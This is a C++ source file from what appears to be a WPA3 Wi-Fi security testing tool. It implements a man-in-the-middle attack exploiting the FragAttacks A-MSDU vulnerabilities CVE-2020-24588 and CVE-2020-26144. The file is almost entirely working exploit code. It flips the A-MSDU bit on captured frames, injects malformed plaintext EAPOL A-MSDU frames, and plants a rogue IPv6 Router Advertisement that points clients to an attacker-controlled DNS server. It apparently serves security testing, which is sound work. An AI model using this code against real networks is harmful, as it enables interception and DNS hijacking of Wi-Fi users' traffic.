#include "attacks/mc_mitm/amsdu/amsdu.h"
#include <array>
#include <cerrno>
#include <cstring>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdexcept>
#include <string>
#include <string_view>
#include <sys/socket.h>
#include <system_error>
#include <thread>
#include <unistd.h>
#include "attacks/mc_mitm/mc_mitm_hooks.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/log.h"
#include "net_parser/byte_order.h"
#include "net_parser/dot11/amsdu.h"
#include "net_parser/dot11/ccmp_defs.h"
#include "net_parser/dot11/common.h"
#include "net_parser/dot11/data.h"
#include "net_parser/dot11/mgmt.h"
#include "net_parser/eap_defs.h"
#include "net_parser/icmpv6_defs.h"
#include "net_parser/ipv4_defs.h"
#include "net_parser/ipv6_defs.h"
#include "net_parser/llc_snap_defs.h"
#include "net_parser/radiotap_defs.h"
#include "net_parser/tcp_defs.h"

namespace wpa3_tester::amsdu {
using namespace std;
constexpr uint16_t TRIGGER_IP_ID = 34; // A-MSDU subframe-1 length field = IP.id
constexpr uint16_t TRIGGER_SRC_PORT = 12345;
constexpr uint16_t TRIGGER_DST_PORT = 80;
constexpr uint16_t QOS_DATA_SEQ_NUM = 0;
constexpr uint8_t TRIGGER_PADDING_BYTE = 'A';
// FragAttacks amsdu-inject-bad
// Linux 5.10 strip the valid LLC/SNAP header from the start of a flipped A-MSDU
constexpr string_view TRIGGER_SOURCE_IP = "3.5.1.1";
// The source IP 3.5.1.1 makes the bogus first subframe length field 0x0305 (=773), and 748 TCP padding bytes
// make IPv4+TCP+padding exactly 788 bytes -> real subframe starts at offset 788
constexpr size_t TRIGGER_TCP_PADDING_SIZE = 748;
constexpr size_t TRIGGER_PADDING_SIZE = sizeof(ipv4::Header) + sizeof(tcp::Header) + TRIGGER_TCP_PADDING_SIZE;
constexpr string_view RA_SOURCE_IPV6 = "fe80::1";
constexpr string_view RA_DESTINATION_IPV6 = "ff02::1";
constexpr uint16_t DNS_TRANSACTION_ID = 0x1337;
constexpr uint16_t DNS_FLAGS_RECURSION_DESIRED = 0x0100;
constexpr uint16_t DNS_QDCOUNT_ONE = 1;
constexpr uint16_t DNS_COUNT_ZERO = 0;
constexpr uint16_t DNS_TYPE_A = 1;
constexpr uint16_t DNS_CLASS_IN = 1;
constexpr uint8_t DNS_NAME_TERMINATOR = 0;
constexpr uint16_t DNS_PORT = 53;
constexpr int DNS_QUERY_DELAY_MS = 1000;
constexpr size_t DNS_QUERY_RESERVE_SIZE = 32;
constexpr array<string_view, 2> DNS_QUERY_LABELS = { "a", "test" };
constexpr size_t IPV4_MAPPED_PREFIX_SIZE = 12;
constexpr size_t IPV4_MAPPED_MARKER_SIZE = 2;
constexpr uint8_t IPV4_MAPPED_ZERO_BYTE = 0;
constexpr uint8_t IPV4_MAPPED_MARKER_BYTE = 0xff;
constexpr size_t MALFORMED_EAPOL_LEAD_SIZE = 8;
constexpr uint8_t MALFORMED_FILL_BYTE = 'X';
constexpr uint8_t MALFORMED_PAD_BYTE = 'Y';
constexpr uint16_t MALFORMED_BOGUS_LENGTH = 16;
constexpr size_t MALFORMED_BOGUS_DATA_SIZE = MALFORMED_BOGUS_LENGTH;
constexpr size_t MALFORMED_PAD_SIZE = 2;
constexpr uint8_t MALFORMED_EAPOL_LENGTH_BYTE = 0;
constexpr array MALFORMED_EAPOL_HEADER = {
	eap::EAPOL_VERSION,
	static_cast<uint8_t>(eap::EAPOL_EAP),
	MALFORMED_EAPOL_LENGTH_BYTE,
	MALFORMED_EAPOL_LENGTH_BYTE,
};
constexpr size_t MALFORMED_PREFIX_SIZE = sizeof(llc_snap::Header) + MALFORMED_EAPOL_HEADER.size() +
	MALFORMED_EAPOL_LEAD_SIZE + sizeof(uint16_t) + MALFORMED_BOGUS_DATA_SIZE + MALFORMED_PAD_SIZE;
constexpr int SOCKET_OPTION_ENABLED = 1;

static vector<uint8_t> build_dns_query() {
	vector<uint8_t> query;
	query.reserve(DNS_QUERY_RESERVE_SIZE);
	const auto append_u16 = [&query](const uint16_t value) {
		const auto bytes = byte_order::to_be(value);
		query.insert(query.end(), bytes.begin(), bytes.end());
	};
	append_u16(DNS_TRANSACTION_ID);
	append_u16(DNS_FLAGS_RECURSION_DESIRED);
	append_u16(DNS_QDCOUNT_ONE);
	append_u16(DNS_COUNT_ZERO);
	append_u16(DNS_COUNT_ZERO);
	append_u16(DNS_COUNT_ZERO);
	for(const auto label: DNS_QUERY_LABELS) {
		query.push_back(static_cast<uint8_t>(label.size()));
		query.insert(query.end(), label.begin(), label.end());
	}
	query.push_back(DNS_NAME_TERMINATOR);
	append_u16(DNS_TYPE_A);
	append_u16(DNS_CLASS_IN);
	return query;
}

// Hooks: fire CVE-2020-26144 injection once the MitM is live
class AmsduHooks: public McMitmHooks {
	AmsduAttack *attack_;
public:
	explicit AmsduHooks(AmsduAttack *a):
		attack_(a) {}

	void on_client_connected(McMitm &) override { attack_->schedule_hooks(); }
};

void AmsduAttack::run(RunStatus &rs, const int timeout_sec) {
	if(!victim_ip.empty()) { trigger_inner_size_ = compute_trigger_inner_size(); }
	set_hooks(make_unique<AmsduHooks>(this));
	McMitm::run(rs, timeout_sec);
}

void AmsduAttack::handle_rx_real_chan(const frame_raw_t &raw) {
	process_pending_hooks();
	if(is_trigger_frame(raw)) {
		const bool first = !cve24588_flipped_;
		log(LogLevel::INFO,
			"A-MSDU CVE-2020-24588: trigger frame{} (inner={}B), flipping A-MSDU bit",
			first ? "" : " retry",
			trigger_inner_size_);
		frame_raw_t modified = raw;
		flip_amsdu_bit(modified);
		// each trigger packet is a separate encrypted frame from the real AP
		// flip and transmit all of them (because the single monitor-injected frame has no MAC retransmission)
		send_to_rogue(modified);
		cve24588_flipped_ = true;
		return;
	}
	McMitm::handle_rx_real_chan(raw);
}

void AmsduAttack::handle_rx_rogue_chan(const frame_raw_t &raw) {
	process_pending_hooks();
	McMitm::handle_rx_rogue_chan(raw);
	// client is already associated with the real AP
	// first data frame from the client on the rogue channel proves the relay is active
	if(client_state.get_state() < ClientState::GotMitm && is_client_data_frame(raw)) {
		log(LogLevel::INFO, "A-MSDU: MitM relay active, client data on rogue channel");
		client_state.update_state(ClientState::GotMitm);
		if(hooks) { hooks->on_client_connected(*this); }
	}
	process_pending_hooks();
}

bool AmsduAttack::is_client_data_frame(const frame_raw_t &raw) const {
	if(raw.size() < radiotap::RT_HDR_SIZE) { return false; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return false; }
	const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(hdr->type() != dot11::TYPE_DATA) { return false; }
	return hdr->addr2 == client_state.get_mac() && hdr->addr1 == ap.get(SK::mac);
}

void AmsduAttack::schedule_hooks() {
	if(hook_delay_ms <= 0) {
		fire_hooks();
		return;
	}
	hooks_deadline_ = std::chrono::steady_clock::now() + std::chrono::milliseconds(hook_delay_ms);
	hooks_pending_ = true;
	log(LogLevel::INFO, "A-MSDU hooks scheduled in {} ms", hook_delay_ms);
}

void AmsduAttack::inject_amsdu_26144() {
	if(!inject_eapol_amsdu || cve26144_injected_) { return; }
	cve26144_injected_ = true;
	log(LogLevel::INFO, "A-MSDU CVE-2020-26144: injecting plaintext EAPOL A-MSDU -> real AP (dns={})", attacker_dns_v6);
	const MacAddr ap_mac = ap.get(SK::mac);
	const MacAddr client_mac = client_state.get_mac();
	const auto payload = build_amsdu_payload();
	const auto frame = dot11::make_qos_data_frame(ap_mac,
		client_mac,
		ap_mac,
		QOS_DATA_SEQ_NUM,
		dot11::QOS_AMSDU_PRESENT,
		/*to_ds=*/true,
		/*from_ds=*/false,
		false,
		payload);
	send_to_real(ensure_radiotap(frame));
}

void AmsduAttack::send_trigger_24588() {
	if(victim_ip.empty() || cve24588_flipped_) { return; }
	log(LogLevel::INFO, "A-MSDU CVE-2020-24588: sending {} trigger packets to {}", trigger_count, victim_ip);
	// TCP payload = sf2 (bytes [sf1_size..] of full A-MSDU payload)
	const auto sf2 = build_ra_subframe(ap.get(SK::mac));
	ipv4::Address dst_addr{};
	try {
		dst_addr = ipv4::parse_address(victim_ip);
	} catch(const std::invalid_argument &) {
		log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: invalid victim_ip '{}'", victim_ip);
		return;
	}
	sockaddr_in dst{};
	dst.sin_family = AF_INET;
	memcpy(&dst.sin_addr, dst_addr.data(), dst_addr.size());
	// Trigger must originate on the AP's side of the link, otherwise it never
	// traverses the real AP (root netns has no route to the client subnet).
	const ipv4::Address src_addr = ipv4::parse_address(TRIGGER_SOURCE_IP);
	constexpr tcp::SegmentFields tcp_fields{
		.src_port = TRIGGER_SRC_PORT,
		.dst_port = TRIGGER_DST_PORT,
		.flags = tcp::FLAG_SYN,
		.window = tcp::WINDOW_MAX,
	};
	vector<uint8_t> tcp_payload;
	tcp_payload.reserve(TRIGGER_TCP_PADDING_SIZE + sf2.size());
	tcp_payload.insert(tcp_payload.end(), TRIGGER_TCP_PADDING_SIZE, TRIGGER_PADDING_BYTE);
	tcp_payload.insert(tcp_payload.end(), sf2.begin(), sf2.end());
	const auto tcp_segment = tcp::make_segment(src_addr, dst_addr, tcp_fields, tcp_payload);
	const auto pkt = ipv4::make_packet(src_addr, dst_addr, ipv4::PROTO_TCP, TRIGGER_IP_ID, tcp_segment);
	// Send from inside the AP's network namespace so the packet is routed
	// through the real AP and encrypted towards the victim.
	const std::string ap_netns = ap[SK::netns].value_or("");
	const string netns_label = ap_netns.empty() ? "root" : ap_netns;
	int nfd = -1;
	if(!ap_netns.empty()) {
		nfd = open(("/var/run/netns/" + ap_netns).c_str(), O_RDONLY | O_CLOEXEC);
		if(nfd < 0) {
			log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: cannot open netns '{}': {}", ap_netns, strerror(errno));
			return;
		}
	}
	try {
		std::jthread worker([&]() {
			if(nfd >= 0 && setns(nfd, CLONE_NEWNET) != 0) {
				log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: setns '{}' failed: {}", ap_netns, strerror(errno));
				return;
			}
			const int fd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
			if(fd < 0) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: socket failed in netns '{}': {}",
					netns_label,
					strerror(errno));
				return;
			}
			constexpr int on = SOCKET_OPTION_ENABLED;
			if(setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on)) != 0) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: setsockopt IP_HDRINCL failed in netns '{}': {}",
					netns_label,
					strerror(errno));
				close(fd);
				return;
			}
			if(setsockopt(fd, IPPROTO_IP, IP_FREEBIND, &on, sizeof(on)) != 0) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: setsockopt IP_FREEBIND failed in netns '{}': {}",
					netns_label,
					strerror(errno));
				close(fd);
				return;
			}
			int sent = 0;
			for(int i = 0; i < trigger_count; ++i) {
				if(sendto(fd, pkt.data(), pkt.size(), 0, reinterpret_cast<const sockaddr *>(&dst), sizeof(dst)) >= 0) {
					sent++;
				} else {
					log(LogLevel::ERROR,
						"A-MSDU CVE-2020-24588: sendto {}/{} failed in netns '{}': {}",
						i + 1,
						trigger_count,
						netns_label,
						strerror(errno));
				}
			}
			close(fd);
			if(sent != trigger_count) {
				log(LogLevel::ERROR,
					"A-MSDU CVE-2020-24588: sent only {}/{} trigger packets in netns '{}'",
					sent,
					trigger_count,
					netns_label);
			} else {
				log(LogLevel::INFO,
					"A-MSDU CVE-2020-24588: sent {} trigger packets src={} netns={}",
					trigger_count,
					string(TRIGGER_SOURCE_IP),
					netns_label);
			}
		});
	} catch(const std::system_error &e) {
		if(nfd >= 0) { close(nfd); }
		log(LogLevel::ERROR, "A-MSDU CVE-2020-24588: cannot start trigger thread: {}", e.what());
		return;
	}
	if(nfd >= 0) { close(nfd); }
}

void AmsduAttack::process_pending_hooks() {
	const auto now = std::chrono::steady_clock::now();
	if(hooks_pending_ && now >= hooks_deadline_) {
		hooks_pending_ = false;
		fire_hooks();
	}
	if(dns_pending_ && now >= dns_deadline_) {
		dns_pending_ = false;
		send_dns_query();
	}
}

void AmsduAttack::fire_hooks() {
	inject_amsdu_26144();
	send_trigger_24588();
	// Give the injected RA a moment to reach the client stack, then simulate an
	// application DNS lookup towards the RDNSS server from the poisoned RA.
	if((inject_eapol_amsdu || !victim_ip.empty()) && !dns_sent_ && !attacker_dns_v6.empty()) {
		dns_deadline_ = std::chrono::steady_clock::now() + std::chrono::milliseconds(DNS_QUERY_DELAY_MS);
		dns_pending_ = true;
		log(LogLevel::INFO,
			"A-MSDU: scheduling DNS query from client to {} in {} ms",
			attacker_dns_v6,
			DNS_QUERY_DELAY_MS);
	}
}

void AmsduAttack::send_dns_query() {
	if(dns_sent_) { return; }
	dns_sent_ = true;
	ipv6::Address dns_addr{};
	try {
		dns_addr = ipv6::parse_address(attacker_dns_v6);
	} catch(const std::invalid_argument &) {
		log(LogLevel::ERROR, "A-MSDU: invalid attacker_dns_v6 '{}'", attacker_dns_v6);
		return;
	}
	const auto query = build_dns_query();
	bool v4mapped = true;
	for(size_t i = 0; i < IPV4_MAPPED_PREFIX_SIZE; ++i) {
		const bool marker = i + IPV4_MAPPED_MARKER_SIZE >= IPV4_MAPPED_PREFIX_SIZE;
		const uint8_t expected = marker ? IPV4_MAPPED_MARKER_BYTE : IPV4_MAPPED_ZERO_BYTE;
		if(dns_addr[i] != expected) {
			v4mapped = false;
			break;
		}
	}
	const std::string client_netns = sta[SK::netns].value_or("");
	if(client_netns.empty()) {
		log(LogLevel::WARNING, "A-MSDU: skipping DNS query, client has no netns");
		return;
	}
	const int nfd = open(("/var/run/netns/" + client_netns).c_str(), O_RDONLY | O_CLOEXEC);
	if(nfd < 0) {
		log(LogLevel::ERROR, "A-MSDU: cannot open client netns '{}': {}", client_netns, strerror(errno));
		return;
	}
	log(LogLevel::INFO, "A-MSDU: sending DNS query from client to {}", attacker_dns_v6);
	try {
		std::jthread worker([&]() {
			if(setns(nfd, CLONE_NEWNET) != 0) {
				log(LogLevel::ERROR, "A-MSDU: DNS setns '{}' failed: {}", client_netns, strerror(errno));
				return;
			}
			sockaddr_storage dst{};
			socklen_t dst_len = 0;
			int fd = -1;
			if(v4mapped) {
				fd = socket(AF_INET, SOCK_DGRAM, 0);
				if(fd < 0) {
					log(LogLevel::ERROR, "A-MSDU: DNS socket failed in netns '{}': {}", client_netns, strerror(errno));
					return;
				}
				auto *d = reinterpret_cast<sockaddr_in *>(&dst);
				d->sin_family = AF_INET;
				d->sin_port = htons(DNS_PORT);
				memcpy(&d->sin_addr, dns_addr.data() + ipv6::ADDR_LEN - ipv4::ADDR_LEN, ipv4::ADDR_LEN);
				dst_len = sizeof(sockaddr_in);
			} else {
				fd = socket(AF_INET6, SOCK_DGRAM, 0);
				if(fd < 0) {
					log(LogLevel::ERROR, "A-MSDU: DNS socket failed in netns '{}': {}", client_netns, strerror(errno));
					return;
				}
				auto *d = reinterpret_cast<sockaddr_in6 *>(&dst);
				d->sin6_family = AF_INET6;
				d->sin6_port = htons(DNS_PORT);
				memcpy(&d->sin6_addr, dns_addr.data(), ipv6::ADDR_LEN);
				dst_len = sizeof(sockaddr_in6);
			}
			const auto rc =
				sendto(fd, query.data(), query.size(), 0, reinterpret_cast<const sockaddr *>(&dst), dst_len);
			if(rc < 0) {
				log(LogLevel::ERROR,
					"A-MSDU: DNS query send failed in netns '{}' to {}: {}",
					client_netns,
					attacker_dns_v6,
					strerror(errno));
			} else {
				log(LogLevel::INFO,
					"A-MSDU: DNS query sent from client netns '{}' to {}",
					client_netns,
					attacker_dns_v6);
			}
			close(fd);
		});
	} catch(const std::system_error &e) {
		close(nfd);
		log(LogLevel::ERROR, "A-MSDU: cannot start DNS query thread: {}", e.what());
		return;
	}
	close(nfd);
}

// CVE-2020-24588 - detect trigger frame, flip A-MSDU bit
bool AmsduAttack::is_trigger_frame(const frame_raw_t &raw) const {
	if(trigger_inner_size_ == 0) { return false; }
	if(client_state.get_state() < ClientState::GotMitm) { return false; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(!rt_len) { return false; }
	if(raw.size() < rt_len + dot11::QOS_DATA_HDR_SIZE) { return false; }
	const size_t inner = raw.size() - rt_len;
	if(inner != trigger_inner_size_ && inner != trigger_inner_size_ + dot11::FCS_SIZE) { return false; }
	const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(hdr->type() != dot11::TYPE_DATA) { return false; }
	if(hdr->subtype() != dot11::QOS_DATA) { return false; }
	if(!hdr->is_set(dot11::FC1_FROM_DS)) { return false; }
	if(hdr->is_set(dot11::FC1_TO_DS)) { return false; }
	return true;
}

void AmsduAttack::flip_amsdu_bit(frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(!rt_len) { return; }
	const size_t qos_off = rt_len + sizeof(dot11::MgmtHdr);
	if(raw.size() <= qos_off) { return; }
	raw[qos_off] |= dot11::QOS_AMSDU_PRESENT;
}

size_t AmsduAttack::compute_trigger_inner_size() const {
	const auto sf2 = build_ra_subframe(ap.get(SK::mac));
	return dot11::QOS_DATA_HDR_SIZE + sizeof(dot11::CcmpHeader) + sizeof(llc_snap::Header) + TRIGGER_PADDING_SIZE +
		sf2.size() + sizeof(dot11::CcmpMic);
}

vector<uint8_t> AmsduAttack::build_ra_subframe(const MacAddr &sa) const {
	// ---- ICMPv6 RA broadcast subframe (LLC/SNAP IPv6 + IPv6 + RA + RDNSS) ----
	const ipv6::Address src_v6 = ipv6::parse_address(RA_SOURCE_IPV6);
	const ipv6::Address dst_v6 = ipv6::parse_address(RA_DESTINATION_IPV6);
	const ipv6::Address dns_v6 = ipv6::parse_address(attacker_dns_v6);
	const auto icmpv6 = icmpv6::make_router_advertisement(src_v6, dst_v6, dns_v6);
	const auto ipv6_packet =
		ipv6::make_packet(src_v6, dst_v6, ipv6::NEXT_HEADER_ICMPV6, icmpv6, icmpv6::RA_IPV6_HOP_LIMIT);
	const auto llc_ipv6 = llc_snap::to_bytes(llc_snap::HDR_IPV6);
	vector<uint8_t> sf2_data;
	sf2_data.reserve(sizeof(llc_snap::Header) + ipv6_packet.size());
	sf2_data.insert(sf2_data.end(), llc_ipv6.begin(), llc_ipv6.end());
	sf2_data.insert(sf2_data.end(), ipv6_packet.begin(), ipv6_packet.end());
	return dot11::make_amsdu_subframe(MacAddr::broadcast(), sa, sf2_data, true);
}

vector<uint8_t> AmsduAttack::build_amsdu_payload() const {
	// malformed EAPOL-looking A-MSDU payload (FragAttacks eapol-amsdu-bad)
	// Linux 4.9+/FreeBSD strip the first 8 bytes when they look like LLC/SNAP
	// (our first 8 bytes are AA AA 03 00 00 00 88 8E = EAPOL LLC/SNAP)
	const auto llc_eapol = llc_snap::to_bytes(llc_snap::HDR_EAPOL);
	// AP receives this frame from the client, so subframe SA must match client.
	const auto sf2 = build_ra_subframe(client_state.get_mac());
	vector<uint8_t> payload;
	payload.reserve(MALFORMED_PREFIX_SIZE + sf2.size());
	payload.insert(payload.end(), llc_eapol.begin(), llc_eapol.end());
	// EAPOL header: version=1 (multicast bit in stripped view), type=EAP, len=0
	payload.insert(payload.end(), MALFORMED_EAPOL_HEADER.begin(), MALFORMED_EAPOL_HEADER.end());
	payload.insert(payload.end(), MALFORMED_EAPOL_LEAD_SIZE, MALFORMED_FILL_BYTE);
	const auto bogus_len = byte_order::to_be(MALFORMED_BOGUS_LENGTH);
	payload.insert(payload.end(), bogus_len.begin(), bogus_len.end());
	payload.insert(payload.end(), MALFORMED_BOGUS_DATA_SIZE, MALFORMED_FILL_BYTE);
	payload.insert(payload.end(), MALFORMED_PAD_SIZE, MALFORMED_PAD_BYTE);
	payload.insert(payload.end(), sf2.begin(), sf2.end());
	return payload;
}
}
